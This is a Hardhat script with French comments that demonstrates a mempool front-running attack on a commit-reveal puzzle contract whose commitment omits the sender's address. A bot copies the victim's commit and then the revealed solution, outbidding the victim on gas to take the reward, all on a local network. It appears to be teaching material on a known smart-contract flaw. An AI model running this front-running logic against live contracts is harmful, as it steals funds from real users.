// Attaque de PuzzleWeakCommit : copie du commit, puis copie du reveal (local uniquement)
// Lancer : npx hardhat run scripts/attack-weak-commit.js
const { ethers } = require("hardhat");
const m = require("./utils/mempool");

const VICTIM_FEES = {
  maxPriorityFeePerGas: ethers.parseUnits("2", "gwei"),
  maxFeePerGas: ethers.parseUnits("100", "gwei"),
  gasLimit: 200000n,
};

// Le bot copie le hash sans connaître la solution
async function copyCommit(bot, puzzle) {
  const { tx, call } = await m.findPendingCall(bot, puzzle, "commit");
  console.log("\n[BOT] Commit détecté : je copie le même hash");
  await puzzle.connect(bot).commit(call.args[0], m.feesToOutbid(tx));
}

// Le bot copie la solution et le salt, devenus visibles
async function copyReveal(bot, puzzle) {
  const { tx, call } = await m.findPendingCall(bot, puzzle, "reveal");
  console.log(`\n[BOT] Reveal détecté, solution lue : "${call.args[0]}"`);
  await puzzle.connect(bot).reveal(call.args[0], call.args[1], m.feesToOutbid(tx));
}

async function main() {
  await m.checkLocalNetwork();
  const [, victim, bot] = await ethers.getSigners();
  const names = {
    [victim.address.toLowerCase()]: "VICTIME",
    [bot.address.toLowerCase()]: "BOT",
  };
  const solution = "le-mempool-est-public-7f3a9c";
  const reward = ethers.parseEther("5");
  const puzzle = await ethers.deployContract("PuzzleWeakCommit", [ethers.id(solution)], {
    value: reward,
  });
  console.log("=== ATTAQUE : COMMIT-REVEAL SANS msg.sender ===");

  const victimBefore = await ethers.provider.getBalance(victim);
  const botBefore = await ethers.provider.getBalance(bot);

  await m.stopMining();
  try {
    // Étape 1 : commit. Le hash de la victime ne contient pas son adresse.
    const salt = ethers.hexlify(ethers.randomBytes(32));
    const commitment = ethers.keccak256(
      ethers.AbiCoder.defaultAbiCoder().encode(["string", "bytes32"], [solution, salt])
    );
    await puzzle.connect(victim).commit(commitment, VICTIM_FEES);
    await copyCommit(bot, puzzle);
    await m.printMempool(puzzle, names);
    await m.mineBlock();
    await m.printBlock(puzzle, names);

    // Étape 2 : reveal
    await puzzle.connect(victim).reveal(solution, salt, VICTIM_FEES);
    await copyReveal(bot, puzzle);
    await m.printMempool(puzzle, names);
    await m.mineBlock();
    await m.printBlock(puzzle, names);

    const victimAfter = await ethers.provider.getBalance(victim);
    const botAfter = await ethers.provider.getBalance(bot);
    console.log("\n--- Résultat ---");
    console.log(`Gagnant enregistré          : ${names[(await puzzle.winner()).toLowerCase()]}`);
    console.log(`Victime, bilan gas compris  : ${m.ether(victimAfter - victimBefore)}`);
    console.log(`Bot, bilan gas compris      : ${m.ether(botAfter - botBefore)}`);
    if ((await puzzle.winner()) !== bot.address) throw new Error("L'attaque a échoué");
  } finally {
    await m.restoreMining();
  }
}

main().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
